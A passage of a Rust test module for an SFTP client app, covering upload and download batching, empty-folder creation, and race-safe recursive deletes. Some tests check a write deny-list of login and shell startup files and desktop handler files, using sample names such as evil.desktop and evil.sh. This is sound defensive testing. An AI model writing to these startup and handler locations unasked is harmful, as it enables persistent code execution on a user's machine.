            all.contains("link to a folder") && all.contains("id_ed25519"),
            "{all}"
        );
    }

    /// Files bring the folders above them along. A folder without a file in it or below it does
    /// not come by itself, be it empty or were all its files left out, so the walk names it. A
    /// folder that may not be read is left out with all that is in it.
    #[cfg(unix)]
    #[test]
    fn an_upload_names_the_folders_that_no_file_brings_along() {
        let local = LocalDir::new();
        let base = canonical(&local);
        for dir in ["empty", "docs", "deep/er/still", "left", "config"] {
            std::fs::create_dir_all(base.join("home/site").join(dir)).unwrap();
        }
        std::fs::write(base.join("home/site/docs/b.txt"), b"b").unwrap();
        std::os::unix::fs::symlink("nowhere", base.join("home/site/left/link")).unwrap();
        std::fs::create_dir_all(base.join("home/none")).unwrap();
        let s = sensitive_fixture(&base);
        let pick = |name: &str| {
            let path = base.join("home").join(name).display().to_string();
            serde_json::json!({ "local": path, "remote": format!("/up/{name}") })
        };

        let out = expand_upload_batch(&[pick("site"), pick("none")], &batch(), &s);

        let mut folders: Vec<_> = out.folders.iter().map(|(_, to)| to.as_str()).collect();
        let place = |of: &str| folders.iter().position(|f| *f == of).expect(of);
        assert!(place("/up/site/deep") < place("/up/site/deep/er"));
        assert!(place("/up/site/deep/er") < place("/up/site/deep/er/still"));
        folders.sort();
        let want = [
            "/up/none",
            "/up/site/config",
            "/up/site/deep",
            "/up/site/deep/er",
            "/up/site/deep/er/still",
            "/up/site/empty",
            "/up/site/left",
        ];
        assert_eq!(folders, want);
        assert_eq!(out.jobs.len(), 1);
        assert!(out.outcomes.iter().all(|o| o.status == ItemStatus::Queued));

        // The folder of the app's own data, which may not be read.
        let out = expand_upload_batch(&[pick("site")], &batch(), &{
            let mut places = fixture_locations(&base);
            places.app_data_dir = Some(base.join("home/site/config"));
            places.resolve()
        });
        assert!(out.folders.iter().all(|(_, to)| to != "/up/site/config"));
        let left_out = |w: &String| w.contains("config and everything in it");
        assert!(out.warnings().iter().any(left_out));
    }

    /// A folder is sent without the names to leave out, be they files, folders or links, and says
    /// how many there were. One that loses all that is in it arrives as an empty folder. What the
    /// user has picked himself is sent, whatever its name.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_folder_goes_without_the_names_to_leave_out() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        let local = LocalDir::new();
        let base = canonical(&local);
        let home = base.join("home");
        for file in [
            "site/a.txt",
            "site/node_modules/deep/x.js",
            "site/.git/HEAD",
            "site/src/b.txt",
            "site/src/Node_Modules/x.js",
            "site/only/c.swp",
            "node_modules/m.js",
            "node_modules/node_modules/x.js",
            "c.swp",
        ] {
            fx.write(&format!("/{file}"), b"x");
            std::fs::create_dir_all(home.join(file).parent().unwrap()).unwrap();
            std::fs::write(home.join(file), b"x").unwrap();
        }
        fx.symlink("/site/a.txt", "/site/latest.swp");
        std::os::unix::fs::symlink("nowhere", home.join("site/latest.swp")).unwrap();
        let picks = ["site", "node_modules", "c.swp"];
        let names = r#"{"on":true,"names":["node_modules",".git","*.swp"]}"#;
        let ctx = || ItemCtx {
            leave_out: LeaveOut::read(names).unwrap(),
            ..batch()
        };
        let sent = ["c.swp", "node_modules/m.js", "site/a.txt", "site/src/b.txt"];
        let below = |root: &str, paths: Vec<String>| {
            let mut names: Vec<String> = paths
                .iter()
                .map(|p| p.strip_prefix(root).expect(p).to_string())
                .collect();
            names.sort();
            names
        };

        let items = picks.map(|name| {
            let path = home.join(name).display().to_string();
            serde_json::json!({ "local": path, "remote": format!("/up/{name}") })
        });
        let up = expand_upload_batch(&items, &ctx(), &sensitive_fixture(&base));
        let to = up.jobs.iter().map(|j| j.remote_path.clone()).collect();
        assert_eq!(below("/up/", to), sent);
        assert_eq!(up.left_out, 6);
        let lone = up.folders.iter().map(|(_, to)| to.clone()).collect();
        assert_eq!(below("/up/", lone), ["site/only"]);
        assert_eq!(up.warnings(), Vec::<String>::new());

        let dest = base.join("down");
        let root = format!("{}/", dest.display());
        let items = picks.map(|name| serde_json::json!({ "remote": format!("/{name}") }));
        let get =
            |ctx| expand_download_batch(&sftp, &items, &dest, ctx, SensitiveLocations::current());
        let down = get(ctx()).await.unwrap();
        let to = down.jobs.iter().map(|j| j.local_path.clone()).collect();
        assert_eq!(below(&root, to), sent);
        assert_eq!(down.left_out, 6);
        assert_eq!(below(&root, down.made.clone()), ["site/only"]);
        assert_eq!(down.warnings(), Vec::<String>::new());
        let asked = fx.ops();
        assert!(!asked.iter().any(|op| op.contains("/site/node_modules")));
        assert!(!dest.join("site/node_modules").exists());

        let all = get(batch()).await.unwrap();
        assert_eq!((all.jobs.len(), all.left_out), (9, 0));

        // The command, which needs a window, takes the names of the settings and says how many.
        let code = include_str!("sftp.rs");
        let add = code.split("pub async fn sftp_queue_add(").nth(1).unwrap();
        let add = add.split("\n}\n").next().unwrap();
        assert!(add.contains("leave_out: LeaveOut::in_settings(&app),"));
        assert!(add.contains(r#""leftOut": expansion.left_out,"#));
    }

    /// A download makes its folders before its files. It names the new ones that no file will
    /// follow, as an upload does.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_download_names_the_new_folders_without_files() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        for dir in ["/site/empty", "/site/deep/er", "/site/there", "/none"] {
            fx.mkdir(dir);
        }
        fx.write("/site/docs/more/b.txt", b"b");
        let local = LocalDir::new();
        let dest = canonical(&local);
        std::fs::create_dir_all(dest.join("site/there")).unwrap();
        let items = ["/site", "/none"].map(|remote| serde_json::json!({ "remote": remote }));

        let get =
            || expand_download_batch(&sftp, &items, &dest, batch(), SensitiveLocations::current());
        let out = get().await.unwrap();

        let mut made = out.made.clone();
        let place = |of: &str| made.iter().position(|f| f.ends_with(of)).expect(of);
        assert!(place("site/deep") < place("site/deep/er"));
        made.sort();
        let want = ["none", "site/deep", "site/deep/er", "site/empty"];
        assert_eq!(made, want.map(|f| dest.join(f).display().to_string()));
        assert!(made.iter().all(|f| std::path::Path::new(f).is_dir()));
        assert_eq!(out.jobs.len(), 1);
        assert_eq!(get().await.unwrap().made, Vec::<String>::new(), "again");
    }

    /// Such folders are made on the server. One that exists stays as it is, a file or a link with
    /// its name is not touched, and the note says why the folder is missing. While the files wait
    /// for Resume nothing happens there.
    #[cfg(unix)]
    #[tokio::test]
    async fn an_upload_makes_its_empty_folders_on_the_server() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/up/there/old.txt", b"old");
        fx.write("/up/file", b"theirs");
        fx.mkdir("/elsewhere");
        fx.symlink("/elsewhere", "/up/link");
        let folders = |names: &[&str]| -> Vec<(String, String)> {
            let both = |n: &&str| (format!("/home/me/{n}"), format!("/up/{n}"));
            names.iter().map(both).collect()
        };
        let all = folders(&[
            "new",
            "new/below",
            "there",
            "not/there/yet",
            "file",
            "file/below",
            "link",
        ]);

        let app = app_with_queue();
        let q = app.state::<tfq::TransferQueue>();
        let collection = |hold| tfq::collecting(app.handle(), Vec::new(), hold);

        let mut notes = Notes::default();
        let before = fx.ops().len();
        let made = create_folders(&q, &collection(true), &sftp, &all, "Upload", &mut notes).await;
        assert_eq!(made, Ok(Vec::new()));
        assert_eq!(fx.ops().len(), before, "nothing was asked of the server");
        let waits = "it has no files to send, and only files can wait in the queue. Upload \
                     creates the folder.";
        assert_eq!(notes.to_vec()[0], format!("skipped /home/me/new: {waits}"));
        assert_eq!(notes.to_vec().len(), 5, "none for a folder in one of them");

        let mut notes = Notes::default();
        let made = create_folders(&q, &collection(false), &sftp, &all, "Upload", &mut notes).await;
        let made = made.unwrap();
        assert_eq!(made, ["/up/new", "/up/new/below", "/up/not/there/yet"]);
        assert!(made.iter().all(|folder| fx.path(folder).is_dir()));
        assert_eq!(
            notes.into_vec(),
            [
                "skipped /home/me/file: a file on the server has this name",
                "skipped /home/me/link: a link on the server has this name",
            ]
        );
        assert_eq!(fx.read("/up/file"), b"theirs");
        assert!(fx.path("/up/link").is_symlink());
        assert_eq!(fx.read("/up/there/old.txt"), b"old");

        // Files first: when all was cancelled meanwhile, or the connection is gone, that ends the
        // command, and no folder is made either.
        let code = include_str!("sftp.rs");
        let add = code.split("pub async fn sftp_queue_add(").nth(1).unwrap();
        let add = add.split("\n}\n").next().unwrap();
        let at = |text| add.find(text).expect(text);
        assert!(at("tfq::enqueue_more(&app, jobs, &collecting)") < at("create_folders("));
    }

    fn app_with_queue() -> tauri::App<tauri::test::MockRuntime> {
        let app = tauri::test::mock_app();
        app.manage(tfq::TransferQueue::new());
        app
    }

    /// They are made one after the other, which takes a while with a distant server. Cancel all
    /// and Pause all count from the next one on.
    #[cfg(unix)]
    #[tokio::test]
    async fn cancel_all_and_pause_all_stop_the_empty_folders_too() {
        let ever = std::time::Duration::from_secs(60);
        for cancel in [true, false] {
            let (sftp, fx) = crate::sftp::testkit::serve().await;
            fx.mkdir("/up");
            let app = app_with_queue();
            let q = app.state::<tfq::TransferQueue>();
            let collection = tfq::collecting(app.handle(), Vec::new(), false);
            let folder = |n| (format!("/home/me/{n}"), format!("/up/{n}"));
            let folders: Vec<_> = (0..4).map(folder).collect();
            let mut notes = Notes::default();
            fx.knobs.lock().unwrap().late = vec![("mkdir", ever)];

            let meanwhile = async {
                while !fx.knobs.lock().unwrap().late.is_empty() {
                    tokio::time::sleep(std::time::Duration::from_millis(5)).await;
                }
                match cancel {
                    true => tfq::cancel_all(app.handle()),
                    false => tfq::pause_all(app.handle()),
                }
                fx.knobs.lock().unwrap().hurry = true;
            };
            let create = create_folders(&q, &collection, &sftp, &folders, "Upload", &mut notes);
            let (made, ()) = tokio::join!(create, meanwhile);

            assert_eq!(fx.ops(), ["mkdir /up/0"], "cancel: {cancel}");
            if cancel {
                let why = "Cancel all removed these files too, while they were looked up.";
                assert_eq!(made, Err(why));
            } else {
                assert_eq!(made, Ok(vec!["/up/0".to_string()]));
                assert_eq!(notes.to_vec().len(), 3, "{notes:?}");
            }
        }
    }

    /// Each folder would wait for a silent server as long as the first one.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_silent_server_is_asked_for_one_empty_folder_only() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        sftp.set_timeout(1);
        fx.knobs.lock().unwrap().silent_from = Some(("mkdir", 0));
        let app = app_with_queue();
        let q = app.state::<tfq::TransferQueue>();
        let collection = tfq::collecting(app.handle(), Vec::new(), false);
        let folder = |n| (format!("/home/me/{n}"), format!("/{n}"));
        let folders: Vec<_> = (0..4).map(folder).collect();
        for (folders, who) in [(&folders[..], "0 and 3 more"), (&folders[3..], "3")] {
            let mut notes = Notes::default();
            let made = create_folders(&q, &collection, &sftp, folders, "Upload", &mut notes).await;
            assert_eq!(made, Ok(Vec::new()));
            let why = "no answer from the server (Timeout)";
            assert_eq!(notes.into_vec(), [format!("skipped /home/me/{who}: {why}")]);
        }
    }

    /// The name goes to the server as text. Two that are no text could become one there.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_folder_whose_name_is_no_text_is_not_uploaded() {
        use std::os::unix::ffi::OsStrExt;
        let local = LocalDir::new();
        let base = canonical(&local);
        for name in [&b"bad\xff"[..], b"bad\xfe/below", b"good"] {
            let name = std::ffi::OsStr::from_bytes(name);
            std::fs::create_dir_all(base.join("home/site").join(name)).unwrap();
        }
        let path = base.join("home/site").display().to_string();
        let pick = serde_json::json!({ "local": path, "remote": "/up/site" });
        let out = expand_upload_batch(&[pick], &batch(), &sensitive_fixture(&base));
        let folders: Vec<_> = out.folders.iter().map(|(_, to)| to.as_str()).collect();
        assert_eq!(folders, ["/up/site", "/up/site/good"]);
        let note =
            format!("skipped {path}/bad\u{fffd} and everything in it: its name cannot be sent");
        assert_eq!(out.warnings(), [note.clone(), note]);
    }

    /// More places where a written file runs at login or when a
    /// shell starts. Writing there is refused; reading (dotfile syncing) is
    /// still allowed, and the neighbours stay writable.
    #[test]
    fn ru6a_fix1_login_and_shell_startup_locations_are_refused_for_writes() {
        let Some(home) = dirs::home_dir() else { return };
        let at = |rel: &str| {
            rel.split('/')
                .fold(home.clone(), |p, part| p.join(part))
                .display()
                .to_string()
        };
        for rel in [
            ".config/autostart/evil.desktop",
            ".config/autostart-scripts/evil.sh",
            ".config/plasma-workspace/env/evil.sh",
            ".config/systemd/user/evil.service",
            ".config/systemd/user/default.target.wants/evil.service",
            ".local/share/systemd/user/evil.service",
            ".config/environment.d/50-evil.conf",
            "Library/LaunchAgents/evil.plist",
            ".bash_aliases",
            ".bash_logout",
            ".zlogout",
            ".inputrc",
            ".kshrc",
            ".cshrc",
            ".tcshrc",
            ".xprofile",
            ".xinitrc",
            ".xsession",
            ".xsessionrc",
            ".profile.d/evil.sh",
            ".config/fish/config.fish",
            ".config/fish/conf.d/evil.fish",
            ".config/powershell/Microsoft.PowerShell_profile.ps1",
            ".config/nushell/config.nu",
        ] {
            assert!(
                validate_sftp_local_path(&at(rel), LocalAccess::Write).is_err(),
                "{rel} must not be writable"
            );
        }
        for rel in [".config/fish/config.fish", ".bash_aliases", ".xinitrc"] {
            assert!(
                validate_sftp_local_path(&at(rel), LocalAccess::Read).is_ok(),
                "{rel} may be uploaded"
            );
        }
        for rel in [
            ".config/fishing/x",
            ".config/autostartup",
            ".profile.dx",
            ".config/systemd/other",
        ] {
            assert!(
                validate_sftp_local_path(&at(rel), LocalAccess::Write).is_ok(),
                "{rel} stays writable"
            );
        }
    }

    /// The files that decide which program the desktop's opener starts - the
    /// desktop entries in the XDG data folders and the mimeapps lists in the
    /// XDG config folders, including the ones an `XDG_*_HOME` moves - are
    /// refused for writes, picked in the dialog or typed, and for exports,
    /// and a folder holding them cannot be deleted. Reading stays allowed.
    #[cfg(unix)]
    #[test]
    fn sec_xdg_handler_association_files_are_refused_for_writes() {
        let base = std::path::PathBuf::from("/fixture");
        let home = base.join("home");
        let config = [home.join(".config"), PathBuf::from("/x/cfg")];
        let data = [join_parts(&home, ".local/share"), PathBuf::from("/x/data")];
        let s = Locations {
            handler_settings: handler_settings_locations(&config, &data),
            config_dirs: config.to_vec(),
            ..fixture_locations(&base)
        }
        .resolve();
        let refused = [
            join_parts(&home, ".local/share/applications/evil.desktop"),
            join_parts(&home, ".local/share/applications/mimeinfo.cache"),
            join_parts(&home, ".local/share/applications/sshspan-handler.desktop"),
            join_parts(&home, ".config/mimeapps.list"),
            join_parts(&home, ".config/gnome-mimeapps.list"),
            join_parts(&home, ".config/KDE-mimeapps.list"),
            PathBuf::from("/x/cfg/mimeapps.list"),
            PathBuf::from("/x/cfg/sway-mimeapps.list"),
            PathBuf::from("/x/data/applications/evil.desktop"),
        ];
        for p in &refused {
            for access in [LocalAccess::Write, LocalAccess::DialogWrite] {
                assert_eq!(
                    s.path_refusal(p, p, access),
                    Some(HANDLER_SETTINGS_REFUSAL),
                    "{}",
                    p.display()
                );
            }
            assert_eq!(
                export_refusal(p, &s, false),
                Some(EXPORT_HANDLER_SETTINGS_REFUSAL),
                "{}",
                p.display()
            );
            assert_eq!(s.path_refusal(p, p, LocalAccess::Read), None, "reads stay");
        }
        for p in [
            join_parts(&home, ".local/share/applicationsx/a"),
            join_parts(&home, ".local/share/other.desktop"),
            join_parts(&home, ".config/mimeapps.list.d/a"),
            join_parts(&home, ".config/sub/gnome-mimeapps.list"),
            join_parts(&home, ".config/notes.txt"),
        ] {
            assert_eq!(
                s.path_refusal(&p, &p, LocalAccess::Write),
                None,
                "{} stays writable",
                p.display()
            );
        }
        assert!(s
            .held_by(&join_parts(&home, ".local/share/applications"))
            .is_some());
    }

    /// This machine's handler files are on the write deny-list.
    #[test]
    fn sec_this_machines_handler_files_are_refused_for_writes() {
        let Some(home) = dirs::home_dir() else { return };
        for rel in [
            ".local/share/applications/evil.desktop",
            ".config/mimeapps.list",
            ".config/gnome-mimeapps.list",
        ] {
            let p = join_parts(&home, rel).display().to_string();
            assert_eq!(
                validate_sftp_local_path(&p, LocalAccess::Write).map_err(|e| e.0),
                Err(HANDLER_SETTINGS_REFUSAL.to_string()),
                "{p}"
            );
            assert!(validate_sftp_local_path(&p, LocalAccess::Read).is_ok());
        }
    }

    /// The layout: the XDG folders the environment moves are
    /// covered as well as `~/.config` and `~/.local/share`, and the Windows
    /// PowerShell profiles sit in the real Documents folder and in
    /// `~/Documents`.
    #[test]
    fn ru6a_fix1_startup_locations_follow_the_xdg_folders_and_documents() {
        use std::path::Path;
        let home = Path::new("/h");
        let (startup, shell) = home_startup_locations(
            home,
            &[home.join(".config"), PathBuf::from("/x/cfg")],
            &[home.join(".local").join("share"), PathBuf::from("/x/data")],
        );
        for p in [
            "/h/.config/autostart",
            "/x/cfg/autostart",
            "/x/cfg/systemd/user",
            "/h/.local/share/systemd/user",
            "/x/data/systemd/user",
            "/h/Library/LaunchAgents",
        ] {
            assert!(startup.contains(&PathBuf::from(p)), "{p}: {startup:?}");
        }
        for p in [
            "/h/.bashrc",
            "/h/.zlogout",
            "/h/.profile.d",
            "/h/.config/fish",
            "/x/cfg/fish",
            "/x/cfg/powershell",
        ] {
            assert!(shell.contains(&PathBuf::from(p)), "{p}: {shell:?}");
        }
        assert_eq!(
            powershell_profile_dirs(Some(Path::new("/od/Documents")), Some(home)),
            vec![
                PathBuf::from("/od/Documents/PowerShell"),
                PathBuf::from("/od/Documents/WindowsPowerShell"),
                PathBuf::from("/h/Documents/PowerShell"),
                PathBuf::from("/h/Documents/WindowsPowerShell"),
            ]
        );
        assert_eq!(
            powershell_profile_dirs(Some(&home.join("Documents")), Some(home)).len(),
            2
        );
        let s = Locations {
            shell_startup: powershell_profile_dirs(Some(Path::new("/od/Documents")), None),
            ..Locations::default()
        }
        .resolve();
        let profile = Path::new("/od/Documents/PowerShell/Microsoft.PowerShell_profile.ps1");
        assert!(s.refusal(profile, LocalAccess::Write).is_some());
        assert!(s.refusal(profile, LocalAccess::Read).is_none());
        assert!(s
            .refusal(
                Path::new("/od/Documents/PowerShellScripts/x.ps1"),
                LocalAccess::Write
            )
            .is_none());
    }

    // ─── Servers without type bits ───────

    /// `/t` holds `f`, `d/g`, `flink` (a link to `f`) and `link` (a link to
    /// `/keep`, whose `precious` must survive whatever is done to `/t`), on
    /// a server that leaves the type bits out and answers every READLINK with
    /// `readlink`.
    #[cfg(unix)]
    async fn untyped_tree_with_links(
        readlink: russh_sftp::protocol::StatusCode,
    ) -> (
        crate::sftp::session::SftpSession,
        crate::sftp::testkit::Fixture,
    ) {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/t/f", b"x");
        fx.write("/t/d/g", b"y");
        fx.write("/keep/precious", b"keep me");
        set_mode(&fx, "/keep/precious", 0o644);
        fx.symlink("f", "/t/flink");
        fx.symlink("../keep", "/t/link");
        {
            let mut knobs = fx.knobs.lock().unwrap();
            knobs.untyped_modes = true;
            knobs.readlink_status = Some(readlink);
        }
        (sftp, fx)
    }

    /// With READLINK unsupported, deleting a folder left every plain
    /// file ("could not tell whether it is a file or a folder"). REMOVE is
    /// tried first now - it never follows a link - so files and links go,
    /// folders are emptied and removed, and nothing outside is touched.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_a_delete_without_readlink_removes_files_links_and_folders() {
        use russh_sftp::protocol::StatusCode;
        let (sftp, fx) = untyped_tree_with_links(StatusCode::OpUnsupported).await;

        let deleted = remove_remote_tree(&sftp, "/t").await;

        assert_eq!(deleted, Ok(()));
        assert!(!fx.exists("/t"));
        assert_eq!(fx.read("/keep/precious"), b"keep me");
    }

    /// A server whose READLINK answers "failure" for a link
    /// too. The link was taken for "not a link", opened as a folder - which
    /// follows it - and everything it pointed to was deleted. Even when the
    /// link itself cannot be removed, it is not followed now: it opens as a
    /// folder but does not resolve to itself.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_a_delete_never_empties_the_folder_a_link_points_to() {
        use russh_sftp::protocol::StatusCode;
        let (sftp, fx) = untyped_tree_with_links(StatusCode::Failure).await;
        assert_eq!(remove_remote_tree(&sftp, "/t").await, Ok(()));
        assert!(!fx.exists("/t"));
        assert_eq!(fx.read("/keep/precious"), b"keep me");

        let (sftp, fx) = untyped_tree_with_links(StatusCode::Failure).await;
        fx.knobs
            .lock()
            .unwrap()
            .remove_refused
            .push("/t/link".to_string());
        let err = remove_remote_tree(&sftp, "/t").await.unwrap_err();
        assert!(err.contains("/t/link"), "{err}");
        assert!(fx.exists("/keep/precious"), "{err}");
        assert_eq!(fx.read("/keep/precious"), b"keep me");
    }

    /// The folder the user picked: a link to a folder handed to a
    /// recursive delete is unlinked - the folder it points to is never
    /// emptied - whether or not the server reports types.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_a_recursive_delete_of_a_link_only_unlinks_it() {
        for untyped in [false, true] {
            let (sftp, fx) = crate::sftp::testkit::serve().await;
            fx.write("/keep/precious", b"keep me");
            fx.symlink("keep", "/link");
            fx.knobs.lock().unwrap().untyped_modes = untyped;

            let deleted = remove_remote_tree(&sftp, "/link").await;

            assert_eq!(deleted, Ok(()), "untyped={untyped}");
            assert!(
                std::fs::symlink_metadata(fx.path("/link")).is_err(),
                "untyped={untyped}"
            );
            assert_eq!(fx.read("/keep/precious"), b"keep me", "untyped={untyped}");
        }
    }

    /// A folder - or one of its ancestors - that another user swaps for a
    /// link between its classification and its listing is not walked: the
    /// recursive delete and chmod re-check that the folder still leads where
    /// it did, so nothing outside the picked folder is removed or changed.
    #[cfg(unix)]
    #[tokio::test]
    async fn sec_recursive_delete_stops_at_a_folder_swapped_for_a_link() {
        // (folder opened, folder swapped)
        for (opened, swapped, kept) in [
            ("/t/a", "/t/a", "/outside/f1"),
            ("/t/a/b", "/t/a", "/outside/b/f1"),
        ] {
            let (sftp, fx) = crate::sftp::testkit::serve().await;
            fx.write("/t/a/b/mine", b"x");
            fx.write("/t/a/f1", b"x");
            fx.write("/outside/f1", b"keep");
            fx.write("/outside/b/f1", b"keep");
            fx.knobs.lock().unwrap().swap_dir_for_link_on_opendir =
                Some((opened.into(), swapped.into(), "../outside".into()));

            let result = remove_remote_tree(&sftp, "/t").await;

            assert!(result.is_err(), "{opened}: the swap is reported");
            assert_eq!(fx.read(kept), b"keep", "{opened}: outside file survives");
            assert_eq!(fx.read("/outside/f1"), b"keep", "{opened}");
            assert_eq!(fx.read("/outside/b/f1"), b"keep", "{opened}");
        }
    }

    /// A delete that nobody watches or stops.
    #[cfg(unix)]
    async fn remote_remove(
        sftp: &crate::sftp::session::SftpSession,
        path: &str,
        is_dir: bool,
    ) -> CmdResult<()> {
        let run = RemoteDelete::new(sftp, &|| false, &|_| ());
        remove_entry(&run, path, is_dir).await.map_err(CmdError)
    }

    #[cfg(unix)]
    async fn remove_remote_tree(
        sftp: &crate::sftp::session::SftpSession,
        path: &str,
    ) -> Result<(), String> {
        remote_remove(sftp, path, true).await.map_err(|e| e.0)
    }

    /// `/t/a` with 100 files. Nobody else can write there or above.
    #[cfg(unix)]
    async fn hundred_files() -> (
        crate::sftp::session::SftpSession,
        crate::sftp::testkit::Fixture,
    ) {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        for i in 0..100 {
            fx.write(&format!("/t/a/f{i}"), b"x");
        }
        for folder in ["/", "/t", "/t/a"] {
            set_mode(&fx, folder, 0o755);
        }
        (sftp, fx)
    }

    #[cfg(unix)]
    fn files_in(fx: &crate::sftp::testkit::Fixture, folder: &str) -> usize {
        std::fs::read_dir(fx.path(folder)).unwrap().count()
    }

    /// One look at the folder for each group of files, and none at a file whose kind the
    /// listing tells. It was one of each for every file.
    #[cfg(unix)]
    #[tokio::test]
    async fn the_files_of_a_folder_are_deleted_with_few_other_requests() {
        let (sftp, fx) = hundred_files().await;
        assert_eq!(remove_remote_tree(&sftp, "/t/a").await, Ok(()));
        assert!(!fx.exists("/t/a"));
        let knobs = fx.knobs.lock().unwrap();
        // LSTAT: what it is, and at once itself, the 2 folders above it, and where a login begins.
        // REALPATH: what it is, before the listing, before each of the 4 groups and at the end.
        let asked = (knobs.lstat_calls, knobs.realpath_calls, knobs.ops.len());
        assert_eq!(asked, (5, 7, 100), "LSTAT, REALPATH, REMOVE");
    }

    /// Groups are for folders that no other user can swap. Who can write in a folder above one can.
    /// There each file has a REALPATH before it.
    #[cfg(unix)]
    #[tokio::test]
    async fn sec_files_go_one_by_one_where_another_user_can_swap_their_folder() {
        use crate::sftp::testkit::Fixture;
        let own = |fx: &Fixture, owners: &[(&str, Option<u32>)]| {
            let owners = owners.iter().map(|(path, uid)| (path.to_string(), *uid));
            fx.knobs.lock().unwrap().owners.extend(owners);
        };
        const ROOT: Option<u32> = Some(0);
        const OTHER: Option<u32> = Some(1001);
        // What differs from a tree of the user 1000, who is logged in.
        type Case<'a> = (&'a str, &'a dyn Fn(&Fixture), bool);
        let cases: [Case; 13] = [
            ("nothing", &|_| (), true),
            ("root's", &|fx| own(fx, &[("/", ROOT), ("/t", ROOT)]), true),
            (
                "anyone can write in the folder itself",
                &|fx| set_mode(fx, "/t/a", 0o777),
                true,
            ),
            (
                "another user's itself",
                &|fx| own(fx, &[("/t/a", OTHER)]),
                true,
            ),
            (
                "root's, and nobody knows who asks",
                &|fx| own(fx, &[("/", ROOT), ("/t", ROOT), (".", None)]),
                true,
            ),
            (
                "nobody knows who asks",
                &|fx| own(fx, &[(".", None)]),
                false,
            ),
            ("another user's", &|fx| own(fx, &[("/t", OTHER)]), false),
            (
                "another user's, further up",
                &|fx| own(fx, &[("/", OTHER)]),
                false,
            ),
            ("a group can write", &|fx| set_mode(fx, "/t", 0o775), false),
            (
                "all can write, further up",
                &|fx| set_mode(fx, "/", 0o757),
                false,
            ),
            ("as /tmp is", &|fx| set_mode(fx, "/t", 0o1777), false),
            (
                "no owners",
                &|fx| own(fx, &[("/", None), ("/t", None), (".", None)]),
                false,
            ),
            (
                "nobody may look",
                &|fx| fx.knobs.lock().unwrap().lstat_refused.push("/".into()),
                false,
            ),
        ];
        for (what, change, in_groups) in cases {
            let (sftp, fx) = hundred_files().await;
            own(
                &fx,
                &[("/", Some(1000)), ("/t", Some(1000)), (".", Some(1000))],
            );
            change(&fx);
            assert_eq!(remove_remote_tree(&sftp, "/t/a").await, Ok(()), "{what}");
            assert!(!fx.exists("/t/a"), "{what}");
            let asked = fx.knobs.lock().unwrap().realpath_calls;
            assert_eq!(asked, if in_groups { 7 } else { 103 }, "{what}");
        }
    }

    /// Below a folder that others can write in, files go one by one, and that costs no request
    /// more: the folder was looked at anyway.
    #[cfg(unix)]
    #[tokio::test]
    async fn sec_who_can_write_in_a_folder_counts_for_those_in_it() {
        for (mode, realpaths) in [(0o755, 12), (0o777, 50)] {
            let (sftp, fx) = hundred_files().await;
            for i in 0..40 {
                fx.write(&format!("/t/a/b/f{i}"), b"x");
            }
            set_mode(&fx, "/t/a", mode);
            assert_eq!(remove_remote_tree(&sftp, "/t/a").await, Ok(()));
            let knobs = fx.knobs.lock().unwrap();
            let asked = (knobs.lstat_calls, knobs.realpath_calls);
            assert_eq!(asked, (6, realpaths), "{mode:o}");
        }
    }

    /// Another user sees the first file go, and swaps the folder for a link, or a link on the way to
    /// it for another one. Nothing goes where that leads.
    #[cfg(unix)]
    #[tokio::test]
    async fn sec_recursive_delete_loses_nothing_to_a_swap_at_its_first_file() {
        for (picked, swapped, target) in [
            ("/t/a", "/t/a", "../outside/a"),
            ("/shared/link/a", "/shared/link", "../outside"),
        ] {
            let (sftp, fx) = hundred_files().await;
            for i in 0..100 {
                fx.write(&format!("/outside/a/f{i}"), b"keep");
            }
            fx.symlink("../t", "/shared/link");
            set_mode(&fx, swapped.rsplit_once('/').unwrap().0, 0o777);
            let (at, moved) = (fx.path(swapped), fx.path("/moved"));
            let mut is_first = true;
            fx.knobs.lock().unwrap().on_removed = Some(Box::new(move |_| {
                if std::mem::take(&mut is_first) {
                    std::fs::rename(&at, &moved).unwrap();
                    std::os::unix::fs::symlink(target, &at).unwrap();
                }
            }));

            let deleted = remove_remote_tree(&sftp, picked).await;

            assert_eq!(files_in(&fx, "/outside/a"), 100, "{picked}");
            if swapped == picked {
                let why = deleted.unwrap_err();
                assert!(why.starts_with("/t/a changed while it was"), "{why}");
                assert_eq!(files_in(&fx, "/moved"), 99);
            } else {
                assert_eq!(deleted, Ok(()), "what was picked is where it was");
                assert!(!fx.exists("/t/a"));
            }
        }
    }

    /// The server falls silent. The first request without an answer ends the delete: nobody waits
    /// for another one. What is told says so, after what had failed before.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_delete_ends_at_the_first_request_without_an_answer() {
        // The mode of the folder above, where the server falls silent, and then: how many REMOVEs and
        // REALPATHs it got, and how many files were counted. The first REMOVE fails: it has no
        // answer, or is refused when a REALPATH has none later.
        for (mode, from, removes, realpaths, counted) in [
            (0o755, ("remove", 0), 32, 3, 0),
            (0o777, ("remove", 0), 1, 3, 0),
            (0o755, ("realpath", 4), 32, 4, 31),
            (0o777, ("realpath", 5), 2, 5, 1),
        ] {
            let (sftp, fx) = hundred_files().await;
            set_mode(&fx, "/t", mode);
            {
                let mut knobs = fx.knobs.lock().unwrap();
                knobs.silent_from = Some(from);
                knobs.remove_refusals_left = usize::from(from.0 == "realpath");
            }
            sftp.set_timeout(1);
            let deletion = RemoteDelete::new(&sftp, &|| false, &|_| ());
            let took = std::time::Instant::now();

            let why = remove_entry(&deletion, "/t/a", true).await.unwrap_err();

            let took = took.elapsed().as_millis();
            assert!(took < 1900, "{from:?}: {took} ms");
            let ops = fx.ops();
            assert_eq!(ops.len(), removes, "{from:?}");
            assert_eq!(
                fx.knobs.lock().unwrap().realpath_calls,
                realpaths,
                "{from:?}"
            );
            assert_eq!(deletion.deleted(), counted, "{from:?}");
            assert!(deletion.unanswered.get().is_some(), "so it can be more");
            let first = ops[0].replace("remove", "rm");
            let want = match from.0 {
                "remove" => format!("{first}: Timeout"),
